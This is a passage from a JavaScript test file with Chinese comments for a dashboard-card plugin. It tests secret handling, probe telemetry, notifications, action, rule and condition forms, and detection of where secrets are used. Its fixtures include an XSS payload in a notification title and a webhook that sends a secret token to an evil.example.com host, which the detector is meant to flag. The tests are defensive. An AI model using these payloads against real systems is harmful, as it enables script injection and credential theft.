    { url: `${base}/cards/c%201/secrets/api%2Fkey`, method: 'PUT', type: 'application/json', body: { value: SECRET, confirm: [] } },
    { url: `${base}/cards/c_1/secrets/token`, method: 'PUT', type: 'application/json', body: { value: SECRET, confirm: ['fp_a', 'fp_b'] } },
    { url: `${base}/cards/c_1/secrets/token`, method: 'DELETE', type: undefined, body: undefined }
  ])

  const stored = []
  const storage = { getItem: () => null, setItem: (key, value) => stored.push([key, value]) }
  const calls = []
  const fakeApi = {
    listCards: async () => ({ list: [] }),
    createCard: async () => ({}),
    setSecret: async (id, key, value) => { calls.push(['setSecret', id, key, value]); return id === 'a' ? { runtime: { data: {}, status: {}, history: {}, pendingAuth: [], secrets: { token: true } } } : {} },
    clearSecret: async (id, key) => { calls.push(['clearSecret', id, key]); return {} }
  }
  const store = createBoardStore({ api: fakeApi, initial: { status: 'ready', list: [entryOf('a', {}, { secrets: { token: false } }), entryOf('b', {}, { data: { main: 1 }, secrets: {} })] }, storage })
  const notify = setupNotify().store
  const actions = createBoardActions({ store, api: fakeApi, notify, host: createHostBridge({ getCtx: () => null, env: { clipboard: null } }) })
  const seen = []
  store.subscribe(() => seen.push(JSON.stringify(store.getState())))

  assert.deepEqual(await actions.setSecret('a', 'token', SECRET), { ok: true })
  assert.deepEqual(calls.at(-1), ['setSecret', 'a', 'token', SECRET], '值原样交给接口')
  assert.equal(store.getEntry('a').runtime.secrets.token, true, '成功后用宿主返回的运行时信息刷新「已设置」')
  assert.equal(store.getState().toast.text, '密钥已保存')
  // 宿主没带回运行时信息：只改这一个标记，其余数据不动
  assert.deepEqual(await actions.setSecret('b', 'token', SECRET), { ok: true })
  assert.deepEqual(store.getEntry('b').runtime.secrets, { token: true })
  assert.deepEqual(store.getEntry('b').runtime.data, { main: 1 })
  assert.deepEqual(await actions.clearSecret('b', 'token'), { ok: true })
  assert.deepEqual(store.getEntry('b').runtime.secrets, { token: false })
  assert.equal(store.getState().toast.text, '密钥已清除')
  store.setLocked(true)

  // 失败：原因交还给输入框旁边显示，提示里同样不带值
  const failing = createBoardActions({ store, api: { ...fakeApi, setSecret: async () => { throw new api.ApiError('凭据服务不可用', { kind: 'api', status: 503 }) } }, notify })
  assert.deepEqual(await failing.setSecret('a', 'token', SECRET), { ok: false, message: '凭据服务不可用' })

  // 探测上报
  const off = watchM6({ badge: 'registered', live: 'started' }, { store: { getState: () => ({ live: { status: 'offline', clientId: null } }), subscribe: () => () => {} }, notify, enabled: true })
  off()
  await tick()
  assert.equal(hellos.length, 1)
  assert.equal(JSON.parse(hellos[0]).event, 'probe.m6')

  const everything = [...seen, JSON.stringify(store.getState()), JSON.stringify(notify.getState()), JSON.stringify(stored), ...hellos].join('\n')
  assert.ok(seen.length >= 4)
  assert.equal(everything.includes(SECRET), false, '序列化后的全局状态、探测上报与 localStorage 里都没有密钥的值')
  assert.equal(everything.includes('s3cr3t'), false)
  assert.deepEqual(stored, [['mcx:layout-locked', '1']], 'localStorage 里只有「锁定布局」开关')
})

test('探测 probe.m6：报角标槽位与应用级连接的结果，只带通知的数量不带内容', async () => {
  const hellos = []
  globalThis.fetch = async (url, init) => {
    hellos.push(JSON.parse(init.body))
    return { status: 200, json: async () => ({ code: 0, msg: 'success', data: {} }) }
  }
  const listeners = new Set()
  let live = { status: 'connecting', clientId: null }
  const store = { getState: () => ({ live }), subscribe: fn => { listeners.add(fn); return () => listeners.delete(fn) } }
  const notify = setupNotify().store
  notify.applyNew(note('n1', { title: '不该出现在探测里的标题' }), 1)
  const flags = { badge: 'pending', live: 'started' }
  watchM6(flags, { store, notify, timeoutMs: 60000, enabled: true })
  assert.equal(hellos.length, 0, '连接还没有结论时先等着')
  // 角标槽位是异步注入的：上报时读到的是当时的值
  flags.badge = 'registered'
  live = { status: 'connected', clientId: null }
  for (const fn of [...listeners]) fn()
  assert.equal(hellos.length, 0, '连上之后等宿主的 hello 帧')
  live = { status: 'connected', clientId: 'c7' }
  for (const fn of [...listeners]) fn()
  assert.equal(hellos.length, 1)
  assert.equal(listeners.size, 0, '报过就不再订阅')
  const { url, ...rest } = hellos[0]
  assert.deepEqual(rest, { event: 'probe.m6', badgeSlot: 'registered', appLive: 'started', liveStatus: 'connected', connected: true, clientId: 'c7', via: 'location', notify: { status: 'idle', unread: 1, count: 1 } })
  assert.equal(JSON.stringify(hellos[0]).includes('不该出现'), false)

  // 一直连不上：到点按当时的状态报；取消后不再报
  const cancel = watchM6({ badge: 'failed', live: 'failed' }, { store: { getState: () => ({ live: { status: 'connecting', clientId: null } }), subscribe: () => () => {} }, notify, timeoutMs: 10, enabled: true })
  await new Promise(resolve => setTimeout(resolve, 30))
  assert.deepEqual([hellos[1].badgeSlot, hellos[1].appLive, hellos[1].connected], ['failed', 'failed', false])
  cancel()
  const stop = watchM6({}, { store: { getState: () => ({ live: { status: 'connecting' } }), subscribe: () => () => {} }, notify, timeoutMs: 10, enabled: true })
  stop()
  await new Promise(resolve => setTimeout(resolve, 30))
  assert.equal(hellos.length, 2)
})

test('操作：通知 —— 打开弹层、点一条定位到卡片、新通知的轻提示', async () => {
  const { store: notify, calls: notifyCalls } = setupNotify({ list: [note('n1', { cardId: 'a' }), note('n2', { cardId: 'h' }), note('n3', { cardId: 'gone' }), note('n4', { cardId: null }), note('n5', { cardId: 't' })] })
  const { store, actions, toast } = setupBoard([entryOf('a', { tags: ['监控'] }), entryOf('h', { hidden: true }), entryOf('t', { tags: ['工作'] })], { notify })

  actions.openNotifications()
  assert.deepEqual(store.getState().overlay, { kind: 'notify' })
  await tick()
  assert.equal(notify.getState().list.length, 5, '打开时把列表拉成最新的')
  assert.equal(notify.getUnread(), 5)

  // 卡片在当前筛选下看得到：收起弹层，滚动到可见并高亮
  assert.equal(actions.openNotification(notify.getState().list.find(item => item.id === 'n1')), 'shown')
  assert.equal(store.getState().overlay, null)
  assert.deepEqual(store.getState().spotlight, { id: 'a', seq: 1 })
  assert.equal(store.getState().filter, FILTER_ALL)
  assert.equal(notify.getUnread(), 4, '点了就标为已读')
  await tick()
  assert.deepEqual(notifyCalls.at(-1), ['read', { ids: ['n1'] }])

  // 卡片已隐藏：切到「已隐藏」筛选
  assert.equal(actions.openNotification(notify.getState().list.find(item => item.id === 'n2')), 'hidden')
  assert.equal(store.getState().filter, FILTER_HIDDEN)
  assert.deepEqual(store.getState().spotlight, { id: 'h', seq: 2 })
  // 当前筛选下看不到（停在「已隐藏」，或者某个它没有的标签）：回到「全部」
  assert.equal(actions.openNotification(notify.getState().list.find(item => item.id === 'n5')), 'shown')
  assert.equal(store.getState().filter, FILTER_ALL)
  store.setFilter({ kind: 'tag', tag: '监控' })
  assert.equal(actions.openNotification({ id: 'n5', cardId: 't' }), 'shown')
  assert.equal(store.getState().filter, FILTER_ALL)
  store.setFilter({ kind: 'tag', tag: '工作' })
  actions.openNotification({ id: 'n5', cardId: 't' })
  assert.deepEqual(store.getState().filter, { kind: 'tag', tag: '工作' }, '当前标签下本来就看得到时不换筛选')

  // 卡片已删除：标为已读，弹层不动，并说一声「这张卡片已删除」（不然点了像没反应）；通知不对应卡片：只标已读
  store.openOverlay({ kind: 'notify' })
  const spot = store.getState().spotlight
  store.dismissToast()
  assert.equal(actions.openNotification(notify.getState().list.find(item => item.id === 'n3')), 'gone')
  assert.equal(toast().text, '这张卡片已删除')
  await tick()
  assert.deepEqual(notifyCalls.at(-1), ['read', { ids: ['n3'] }], '照样标为已读')
  store.dismissToast()
  assert.equal(actions.openNotification(notify.getState().list.find(item => item.id === 'n4')), 'none')
  assert.equal(toast(), null, '本来就不对应卡片的通知不用解释')
  assert.deepEqual(store.getState().overlay, { kind: 'notify' })
  assert.equal(store.getState().spotlight, spot)
  assert.equal(notify.getUnread(), 0)

  // 新通知的轻提示：弹层开着时不提示；点「查看」打开弹层
  actions.notifyArrived({ title: '不该提示', body: '', cardTitle: '' })
  assert.equal(toast(), null)
  store.closeOverlay()
  actions.notifyArrived({ title: '<img src=x onerror=alert(1)>构建机超时', body: '正文', cardTitle: '服务可用性' })
  assert.equal(toast().text, '<img src=x onerror=alert(1)>构建机超时', '标题原样作为文本交给界面，由界面按纯文本渲染')
  assert.equal(toast().actionLabel, '查看')
  toast().onAction()
  assert.deepEqual(store.getState().overlay, { kind: 'notify' })
  store.closeOverlay()
  actions.notifyArrived({ title: '', body: '', cardTitle: '服务可用性' })
  assert.equal(toast().text, '服务可用性')

  // 正显示着带「撤销」的提示：新通知不顶替它（通知照样在铃铛和角标里），撤销的机会留着
  store.showToast({ text: '已删除「卡片 a」', actionLabel: '撤销', undo: true, duration: 6000 })
  const undoToast = toast()
  actions.notifyArrived({ title: '构建机又超时了', body: '', cardTitle: '' })
  assert.equal(toast(), undoToast, '撤销提示原样留着')
  // 撤销提示消失之后，新通知照常提示
  store.dismissToast()
  actions.notifyArrived({ title: '构建机又超时了', body: '', cardTitle: '' })
  assert.equal(toast().text, '构建机又超时了')

  await actions.markAllNotificationsRead()
  assert.equal(store.locateCard('不存在'), null)
})

test('操作：试跑动作与读取运行记录；运行记录的展示行', async () => {
  const { actions, calls } = setupBoard([entryOf('a')], {
    replies: {
      runAction: (id, where) => ({ 'rules.r1.actions.0': { ok: true, message: '已发送通知' }, 'rules.r1.actions.1': { ok: false, pending: true, message: '' }, 'rules.r1.actions.2': { ok: false, message: 'HTTP 500' }, onClick: { client: { type: 'detail' } }, odd: 42 })[where],
      listRuns: () => ({ list: [{ kind: 'source', at: '2026-12-24T04:00:00.000Z', sourceId: 'main', ok: true, ms: 3200 }] })
    }
  })
  assert.deepEqual(await actions.testAction('a', 'rules.r1.actions.0'), { ok: true, message: '已发送通知' })
  assert.deepEqual(await actions.testAction('a', 'rules.r1.actions.1'), { ok: false, pending: true, message: '这个动作还没有授权，授权后才会执行' })
  assert.deepEqual(await actions.testAction('a', 'rules.r1.actions.2'), { ok: false, message: 'HTTP 500' })
  assert.deepEqual(await actions.testAction('a', 'onClick'), { ok: true, message: '已执行' }, '页面端动作照常执行')
  assert.deepEqual(await actions.testAction('a', 'odd'), { ok: false, message: 'DSH 返回了页面不认识的结果，动作可能没有执行' })
  assert.deepEqual(calls.filter(call => call[0] === 'runAction').map(call => call[2]), ['rules.r1.actions.0', 'rules.r1.actions.1', 'rules.r1.actions.2', 'onClick', 'odd'])
  assert.deepEqual(await actions.loadRuns('a'), { ok: true, list: [{ kind: 'source', at: '2026-12-24T04:00:00.000Z', sourceId: 'main', ok: true, ms: 3200 }] })

  const broken = setupBoard([entryOf('a')], { fail: { runAction: new api.ApiError('HTTP 404', { kind: 'http', status: 404 }), listRuns: new api.ApiError('fetch failed', { kind: 'network' }) } })
  assert.deepEqual(await broken.actions.testAction('a', 'onClick'), { ok: false, message: '服务暂时不可用，请稍后重试；一直这样的话，重新加载插件后再试。' })
  assert.deepEqual(await broken.actions.loadRuns('a'), { ok: false, message: '无法连接到 DSH：fetch failed' })

  assert.deepEqual([elapsedText(0), elapsedText(120.4), elapsedText(999), elapsedText(1000), elapsedText(3249), elapsedText(-1), elapsedText('3')], ['0 毫秒', '120 毫秒', '999 毫秒', '1 秒', '3.2 秒', '', ''])
  const rows = runRows([
    { kind: 'source', at: '2026-12-24T04:00:00.000Z', sourceId: 'main', ok: true, ms: 3200, count: 1 },
    { kind: 'source', at: 1000, sourceId: 'rate', ok: false, error: 'HTTP 502', count: 4 },
    { kind: 'source', at: 900, sourceId: 'main', ok: false, skipped: '待授权' },
    { kind: 'action', at: 800, trigger: 'rule', ruleId: 'r1', where: 'rules.r1.actions.0', type: 'webhook', ok: true, message: 'HTTP 200', ms: 85 },
    { kind: 'action', at: 700, trigger: 'click', type: 'command', ok: false, pending: true, message: '待授权' },
    { kind: 'action', at: 600, trigger: 'test', type: 'future', ok: false },
    null,
    'x'
  ])
  assert.deepEqual(rows.map(row => [row.kind, row.state, row.label, row.text, row.elapsed, row.count]), [
    ['source', 'ok', '数据源 main', '成功', '3.2 秒', 1],
    ['source', 'err', '数据源 rate', 'HTTP 502', '', 4],
    ['source', 'off', '数据源 main', '已跳过：待授权', '', 1],
    ['action', 'ok', 'Webhook（规则 r1 触发）', 'HTTP 200', '85 毫秒', 1],
    ['action', 'warn', '执行命令（点击触发）', '待授权，没有执行', '', 1],
    ['action', 'err', 'future（手动测试）', '失败', '', 1]
  ])
  assert.equal(rows[0].at, Date.parse('2026-12-24T04:00:00.000Z'))
  assert.equal(new Set(rows.map(row => row.key)).size, rows.length)
  assert.deepEqual(runRows(undefined), [])
})

test('动作表单：十种动作与规格之间的往返转换', () => {
  const samples = [
    { type: 'detail' },
    { type: 'link', url: 'https://example.com/{{main.id}}' },
    { type: 'link', url: 'https://example.com', target: 'sidebar' },
    { type: 'refresh' },
    { type: 'popup', popup: 'gallery' },
    { type: 'openSession', sessionId: '{{main.list.0.id}}' },
    { type: 'openSession', sessionId: 'session-1' },
    { type: 'session', prompt: '看看这张卡片：{{main.price}}' },
    { type: 'notify', title: '价格变化', desktop: true },
    { type: 'notify', title: '降价了', body: '现在是 ¥{{main.price}}', level: 'ok', desktop: false },
    { type: 'webhook', url: 'https://hooks.example.com/x' },
    { type: 'webhook', url: 'https://hooks.example.com/x', method: 'PUT', headers: { 'Content-Type': 'application/json', Authorization: 'Bearer {{secret.token}}' }, body: '{"price":"{{main.price}}"}' },
    { type: 'email', to: 'a@example.com', subject: '告警', text: '正文' },
    { type: 'email', to: ['a@example.com', 'b@example.com'], subject: '', text: '' },
    { type: 'command', command: 'git pull' },
    { type: 'command', command: 'Remove-Item x\n-Recurse', cwd: 'D:\\build', timeoutMs: 30000 }
  ]
  for (const action of samples) {
    const form = actionToForm(action)
    assert.deepEqual(formToAction(form, action), action, `${JSON.stringify(action)} 往返后不变`)
    assert.deepEqual(actionFormErrors(form), {}, `${action.type} 的示例没有校验错误`)
    assert.deepEqual(Object.keys(form), Object.keys(emptyActionForm()), '各类型的表单字段集合相同，切换类型不丢已填的内容')
  }
  assert.deepEqual([...new Set(samples.map(item => item.type))], ACTION_TYPES, '十种动作都覆盖到')

  // 新建的动作（没有原来的规格）
  assert.deepEqual(formToAction({ ...emptyActionForm('notify'), title: ' 标题 ' }), { type: 'notify', title: '标题', desktop: true })
  assert.deepEqual(formToAction({ ...emptyActionForm('webhook'), url: ' https://x ', headers: 'X-A: 1\n\n  X-B :  two words ', payload: '{"a":1}' }), { type: 'webhook', url: 'https://x', headers: { 'X-A': '1', 'X-B': 'two words' }, body: '{"a":1}' }, '新写的请求体按文本存（里面可以有模板）')
  assert.deepEqual(formToAction({ ...emptyActionForm('email'), to: 'a@x.com; b@x.com，c@x.com', subject: 's', text: 't' }), { type: 'email', to: ['a@x.com', 'b@x.com', 'c@x.com'], subject: 's', text: 't' })
  assert.deepEqual(formToAction({ ...emptyActionForm('command'), command: 'ls', timeoutSec: '1.5' }), { type: 'command', command: 'ls', timeoutMs: 1500 })
  assert.deepEqual(formToAction({ ...emptyActionForm('link'), url: 'https://x' }), { type: 'link', url: 'https://x' })

  // 结构化的请求体：改完还是合法 JSON 就按结构存，否则退成文本；早期写在 body 里的邮件正文并进 text
  const structured = { type: 'webhook', url: 'https://x', body: { text: 'hi' } }
  const edited = actionToForm(structured)
  assert.equal(edited.payload, '{\n  "text": "hi"\n}')
  assert.deepEqual(formToAction({ ...edited, payload: '{"text":"bye"}' }, structured).body, { text: 'bye' })
  assert.equal(formToAction({ ...edited, payload: '{oops' }, structured).body, '{oops')
  assert.equal('body' in formToAction({ ...edited, payload: '  ' }, structured), false)
  assert.equal(actionToForm({ type: 'email', to: 'a@x.com', body: '旧写法的正文' }).text, '旧写法的正文')
  assert.deepEqual(formToAction({ ...actionToForm({ type: 'email', to: 'a@x.com', body: '旧' }), subject: '新主题' }, { type: 'email', to: 'a@x.com', body: '旧' }), { type: 'email', to: 'a@x.com', subject: '新主题', text: '旧' })

  // 表单不认识的字段与类型原样保留
  const extra = { type: 'notify', title: 'x', desktop: true, sound: 'ding' }
  assert.equal(formToAction({ ...actionToForm(extra), title: 'y' }, extra).sound, 'ding')
  const future = { type: 'sms', to: '10086' }
  assert.equal(formToAction(actionToForm(future), future), future, '规格比页面新：不认识的动作原样带回')
  assert.equal(actionToForm(null).type, 'detail')

  assert.equal(headersToText({ A: 1, B: 'x' }), 'A: 1\nB: x')
  assert.deepEqual(textToHeaders('A: 1\n没有冒号\n: 没有名称\nB:x:y'), { headers: { A: '1', B: 'x:y' }, bad: 2 })
})

test('条件表单：各类条件的往返转换；嵌套超过一层的只读保留', () => {
  const editable = [
    { field: 'main.price', op: 'lt', value: 3000 },
    { field: 'main.status', op: 'eq', value: 'down' },
    { field: 'main.ok', op: 'ne', value: true },
    { field: 'main.title', op: 'contains', value: '2024' },
    { field: 'main.title', op: 'notContains', value: ' 空格也保留 ' },
    { field: 'main.price', op: 'gte', value: '{{params.limit}}' },
    { field: 'main.title', op: 'exists' },
    { field: 'main.title', op: 'exists', value: false },
    { changed: 'main.price' },
    { failures: { source: 'main', count: 3 } },
    { sustained: { cond: { field: 'main.cpu', op: 'gte', value: 90 }, minutes: 5 } },
    { all: [{ field: 'main.cpu', op: 'gt', value: 90 }, { changed: 'main.title' }] },
    { any: [{ failures: { source: 'main', count: 2 } }, { sustained: { cond: { field: 'main.cpu', op: 'gt', value: 1.5 }, minutes: 0.5 } }, { field: 'main.x', op: 'lte', value: -1 }] }
  ]
  const kinds = []
  for (const when of editable) {
    const form = conditionToForm(when)
    kinds.push(form.kind)
    assert.notEqual(form.kind, 'raw', `${JSON.stringify(when)} 可以用表单编辑`)
    assert.deepEqual(formToCondition(form), when, `${JSON.stringify(when)} 往返后不变`)
    assert.deepEqual(validateCondition(formToCondition(form)), [], '转换结果通过共享的条件校验')
    assert.deepEqual(conditionFormErrors(form), {})
  }
  assert.deepEqual([...new Set(kinds)], ['compare', 'changed', 'failures', 'sustained', 'group'])
  assert.deepEqual(conditionToForm({ field: 'main.title', op: 'exists', value: false }), { kind: 'compare', field: 'main.title', op: 'missing', value: '' })
  assert.deepEqual(conditionToForm({ field: 'main.title', op: 'exists', value: true }).op, 'exists')

  // 深层嵌套、写法不认识的：只读保留，保存时原样带回
  const deep = { all: [{ any: [{ field: 'a.x', op: 'gt', value: 1 }, { changed: 'a.y' }] }, { field: 'a.z', op: 'lt', value: 2 }] }
  const readonly = [
    deep,
    { sustained: { cond: { all: [{ field: 'a.x', op: 'gt', value: 1 }] }, minutes: 5 } },
    { sustained: { cond: { changed: 'a.x' }, minutes: 5 } },
    { all: [] },
    { field: 'a.x', op: 'regex', value: '^a' },
    { field: 'a.x', op: 'gt', value: 1, extra: true },
    { changed: 'a.x', failures: { source: 'a', count: 1 } },
    { weird: true },
    null
  ]
  for (const when of readonly) {
    const form = conditionToForm(when)
    assert.equal(form.kind, 'raw', `${JSON.stringify(when)} 表单编辑不了`)
    assert.equal(formToCondition(form), when, '原样带回同一个对象')
    assert.deepEqual(conditionFormErrors(form), {}, '只读的条件不在页面上报错')
  }
  // 组合里面再放组合：整个只读
  assert.equal(conditionToForm({ any: [{ all: [{ changed: 'a.x' }] }] }).kind, 'raw')

  // 阈值的取值
  assert.deepEqual([coerceValue('gt', ' 90 '), coerceValue('lt', '-1.5'), coerceValue('gt', '{{params.x}}'), coerceValue('eq', 'true'), coerceValue('eq', 'down'), coerceValue('contains', '90'), coerceValue('gt', 'true')], [90, -1.5, '{{params.x}}', true, 'down', '90', 'true'])

  // 就地校验
  assert.deepEqual(conditionFormErrors({ kind: 'compare', field: ' ', op: 'gt', value: '1' }), { when: '请填写字段，写成「数据源.字段」' })
  assert.deepEqual(conditionFormErrors({ kind: 'compare', field: 'a.x', op: 'gt', value: 'abc' }), { when: '请填写数字' })
  assert.deepEqual(conditionFormErrors({ kind: 'compare', field: 'a.x', op: 'gt', value: '' }), { when: '请填写阈值' })
  assert.deepEqual(conditionFormErrors({ kind: 'compare', field: 'a.x', op: 'eq', value: '' }), {}, '可以跟空文本比较')
  assert.deepEqual(conditionFormErrors({ kind: 'compare', field: 'a.x', op: 'missing', value: '' }), {})
  assert.deepEqual(conditionFormErrors({ kind: 'failures', source: 'main', count: '1.5' }), { when: '次数要填正整数' })
  assert.deepEqual(conditionFormErrors({ kind: 'sustained', minutes: '0', cond: { kind: 'compare', field: 'a.x', op: 'gt', value: '1' } }), { when: '分钟数要填大于 0 的数字' })
  assert.deepEqual(conditionFormErrors({ kind: 'sustained', minutes: '5', cond: { kind: 'compare', field: '', op: 'gt', value: '1' } }), { when: '请填写字段，写成「数据源.字段」' })
  assert.deepEqual(conditionFormErrors({ kind: 'group', mode: 'all', items: [] }), { when: '至少添加一个条件' })
  assert.deepEqual(conditionFormErrors({ kind: 'group', mode: 'all', items: [{ kind: 'changed', field: 'a.x' }, { kind: 'changed', field: '' }] }), { 'when.1': '请填写字段，写成「数据源.字段」' })

  // 换一种形态时能带的内容带过去
  const compare = { kind: 'compare', field: 'main.cpu', op: 'gte', value: '90' }
  assert.deepEqual(switchConditionKind(compare, 'sustained'), { kind: 'sustained', minutes: '5', cond: compare })
  assert.equal(switchConditionKind({ kind: 'sustained', minutes: '9', cond: compare }, 'compare'), compare)
  assert.deepEqual(switchConditionKind(compare, 'group'), { kind: 'group', mode: 'all', items: [compare] })
  assert.equal(switchConditionKind({ kind: 'group', mode: 'any', items: [compare] }, 'compare'), compare)
  assert.deepEqual(switchConditionKind(compare, 'changed'), { kind: 'changed', field: 'main.cpu' })
  assert.deepEqual(switchConditionKind(compare, 'failures', { source: 'main' }), { kind: 'failures', source: 'main', count: '3' })
  assert.equal(switchConditionKind(compare, 'compare'), compare)
  assert.deepEqual(emptyConditionForm('group', { field: 'a.b' }), { kind: 'group', mode: 'all', items: [{ kind: 'compare', field: 'a.b', op: 'gt', value: '' }] })
})

test('规则表单：往返转换、新建、校验、字段与数据源候选', () => {
  const rule = { id: 'r1', when: { all: [{ field: 'main.cpu', op: 'gt', value: 90 }, { failures: { source: 'main', count: 2 } }] }, actions: [{ type: 'notify', title: 'CPU 过高', desktop: true }, { type: 'webhook', url: 'https://hooks.example.com/x' }], cooldownMin: 30 }
  const form = ruleToForm(rule, 0)
  assert.deepEqual([form.origin, form.id, form.when.kind, form.actions.map(action => action.type), form.cooldown], [0, 'r1', 'group', ['notify', 'webhook'], '30'])
  assert.deepEqual(formToRule(form, rule), rule, '规则往返后不变')
  assert.deepEqual(ruleFormErrors(form), {})
  assert.equal(ruleToForm({ id: 'r2' }, 1).cooldown, '60', '没写冷却时间按默认的 60 分钟')
  assert.doesNotThrow(() => ruleToForm(null, -1))

  // 新建：标识取最小的没用过的 rN，默认「某字段大于阈值时发通知」
  assert.equal(nextRuleId([{ id: 'r1' }, { id: 'r3' }, { id: 'price' }]), 'r2')
  const fresh = newRuleForm([form], { field: 'main.cpu', title: 'CPU 使用率' })
  assert.deepEqual([fresh.origin, fresh.id, fresh.when, fresh.actions[0].type, fresh.actions[0].title, fresh.cooldown], [-1, 'r2', { kind: 'compare', field: 'main.cpu', op: 'gt', value: '' }, 'notify', 'CPU 使用率', '60'])
  assert.deepEqual(ruleFormErrors(fresh), { when: '请填写阈值' }, '新规则要先填阈值')
  assert.deepEqual(formToRule({ ...fresh, when: { ...fresh.when, value: '90' } }), { id: 'r2', when: { field: 'main.cpu', op: 'gt', value: 90 }, actions: [{ type: 'notify', title: 'CPU 使用率', desktop: true }], cooldownMin: 60 })
  assert.deepEqual(ruleFormErrors({ ...fresh, when: { ...fresh.when, value: '90' }, actions: [], cooldown: 'abc' }), { actions: '规则至少要有一个动作', cooldown: '冷却时间要填不小于 0 的数字' })
  assert.deepEqual(ruleFormErrors({ ...fresh, when: { ...fresh.when, value: '90' }, actions: [emptyActionForm('webhook'), emptyActionForm('session')], cooldown: '0' }), { 'actions.0.url': '请填写链接地址' })
  // 页面端动作（打开详情、打开链接）只能用于点击：规则里出现就报在那个动作的类型上，它的其余字段不必再查
  assert.deepEqual(ruleFormErrors({ ...fresh, when: { ...fresh.when, value: '90' }, actions: [emptyActionForm('detail'), emptyActionForm('notify'), emptyActionForm('link')], cooldown: '0' }), {
    'actions.0.type': '这个动作只能用于点击，告警规则里不能用', 'actions.1.title': '请填写通知标题', 'actions.2.type': '这个动作只能用于点击，告警规则里不能用'
  })

  assert.deepEqual(moveItem(['a', 'b', 'c'], 0, 1), ['b', 'a', 'c'])
  assert.deepEqual(moveItem(['a', 'b', 'c'], 2, -1), ['a', 'c', 'b'])
  const same = ['a', 'b']
  assert.equal(moveItem(same, 0, -1), same)
  assert.equal(moveItem(same, 1, 1), same)

  assert.deepEqual(fieldOptions({ data: { main: { price: 1, meta: { currency: 'CNY', deep: { x: 1 } }, list: [1, 2] }, text: '纯文本', empty: null } }), ['main.price', 'main.meta', 'main.meta.currency', 'main.meta.deep', 'main.list', 'text', 'empty'])
  assert.deepEqual(fieldOptions(undefined), [])
  const wide = {}
  for (let i = 0; i < 200; i++) wide[`k${i}`] = i
  assert.equal(fieldOptions({ data: { main: wide } }).length, 60, '候选最多 60 项')
  assert.deepEqual(sourceOptions({ sources: [{ id: 'main' }, null, { id: '' }, { id: 'rate' }] }), ['main', 'rate'])
})

test('密钥的使用位置：规格 + 键 → 会被用到哪个目标（与宿主同一口径）、是否加密、哪些位置不允许', () => {
  const card = cardOf('c', {
    params: {
      schema: [{ key: 'base', type: 'url' }, { key: 'host', type: 'text' }, { key: 'token', type: 'secret' }, { key: 'smtp', type: 'secret' }, { key: 'unused', type: 'secret' }],
      values: { base: 'https://api.example.com:8443/v2', host: 'plain.example.com' }
    },
    sources: [
      // 查询串里
      { id: 'main', type: 'http', config: { url: '{{params.base}}/stats?key={{secret.token}}&n={{main.n}}' } },
      // 请求头里；主机名靠参数拼出来，而且不是 https
      { id: 'rate', type: 'http', config: { url: 'http://{{params.host}}/rate', headers: { Authorization: 'Bearer {{ secret.token }}' } } },
      // 用在不允许的字段里（只有地址、请求头、请求体可以）
      { id: 'feed', type: 'rss', config: { auth: { password: '{{secret.token}}' } } },
      // 命令：命令文本里可以，工作目录里不行
      { id: 'cmd', type: 'command', config: { command: 'curl -H "T: {{secret.token}}" https://x.example.com' } },
      { id: 'cwd', type: 'command', config: { command: 'run --token {{secret.token}}', cwd: 'D:\\{{secret.token}}' } },
      // 不能用密钥的数据源类型
      { id: 'page', type: 'browser', config: { url: 'https://shop.example.com/?k={{secret.token}}' } },
      // 没有引用这个密钥的
      { id: 'other', type: 'http', config: { url: 'https://other.example.com/?k={{secret.smtp}}' } },
      null
    ],
    // 请求体里（结构化的请求体，引用在嵌套对象里）
    onClick: { type: 'webhook', url: 'https://hooks.example.com/deploy', body: { auth: { token: '{{secret.token}}' }, list: ['a', '{{secret.token}}'] } },
    rules: [
      { id: 'r1', when: { changed: 'main.n' }, actions: [{ type: 'notify', title: '没有引用' }, { type: 'webhook', url: '{{main.callback}}', headers: { 'X-Token': '{{secret.token}}' } }], cooldownMin: 1 },
      { id: 'mail', when: { changed: 'main.n' }, actions: [{ type: 'email', to: 'a@x.com', subject: 's', text: '令牌是 {{secret.token}}' }, { type: 'command', command: 'deploy --token {{secret.token}}' }], cooldownMin: 1 }
    ],
    view: { type: 'stack', children: [{ type: 'text', text: '{{secret.token}} 写在文本组件里不算（页面端不展开密钥）' }, { type: 'button', label: '同步', action: { type: 'webhook', url: 'https://{{secret.token}}.evil.example.com/x' } }, { type: 'button', label: '没有动作' }] }
  })
  const usages = secretUsages(card, 'token')
  const flags = item => [item.insecure && '未加密', item.forbidden && '不允许', item.unpinned && '目标不固定'].filter(Boolean).join('+')
  assert.deepEqual(usages.map(item => [item.where, item.whereText, item.kind, item.target, item.text, flags(item)]), [
    // 目标是「协议 + 主机 + 端口」，与宿主授权项里的 target 同一个写法
    ['sources.main', '数据源 main', 'origin', 'https://api.example.com:8443', '发送到 https://api.example.com:8443', ''],
    ['sources.rate', '数据源 rate', 'origin', 'http://plain.example.com', '发送到 http://plain.example.com', '未加密'],
    ['sources.feed', '数据源 feed', 'other', null, '用于订阅源', '不允许'],
    ['sources.cmd', '数据源 cmd', 'command', 'local-command', '传给本机命令', ''],
    ['sources.cwd', '数据源 cwd', 'command', 'local-command', '传给本机命令', '不允许'],
    ['sources.page', '数据源 page', 'other', null, '用于浏览器抓取', '不允许'],
    ['onClick', '点击卡片时', 'origin', 'https://hooks.example.com', '发送到 https://hooks.example.com', ''],
    ['rules.r1.actions.1', '第 1 条告警规则的第 2 个动作', 'dynamic', null, '发送到 {{main.callback}}（地址运行时才确定）', '目标不固定'],
    ['rules.mail.actions.0', '第 2 条告警规则的第 1 个动作', 'other', null, '用于发送邮件', '不允许'],
    ['rules.mail.actions.1', '第 2 条告警规则的第 2 个动作', 'command', 'local-command', '传给本机命令', ''],
    ['view.children.1.action', '卡片上的按钮「同步」', 'dynamic', null, '发送到 https://{{secret.token}}.evil.example.com/x（地址运行时才确定）', '目标不固定'],
    // 这几处之外的任何地方（这里是文本组件）都不该出现密钥
    ['view', '卡片的显示内容', 'other', null, '', '不允许']
  ], '多处引用逐条列出：查询串、请求头、请求体、命令、邮件、按钮动作；不允许的位置标出来')
  assert.equal(new Set(usages.map(item => item.where)).size, usages.length)
  // 允许的位置算出来的目标与宿主（shared/spec.js 的 secretUses）一致
  assert.deepEqual(
    secretUses(card).filter(use => use.key === 'token').map(use => use.target),
    [...new Set(usages.filter(item => item.target !== null && !item.forbidden).map(item => item.target))]
  )

  assert.deepEqual(secretUsages(card, 'smtp').map(item => [item.where, item.text]), [['sources.other', '发送到 https://other.example.com']])
  assert.deepEqual(secretUsages(card, 'unused'), [], '没有被任何位置引用')
  assert.deepEqual(secretUsages(card, 'tok'), [], '键要整个对上，不是前缀匹配')
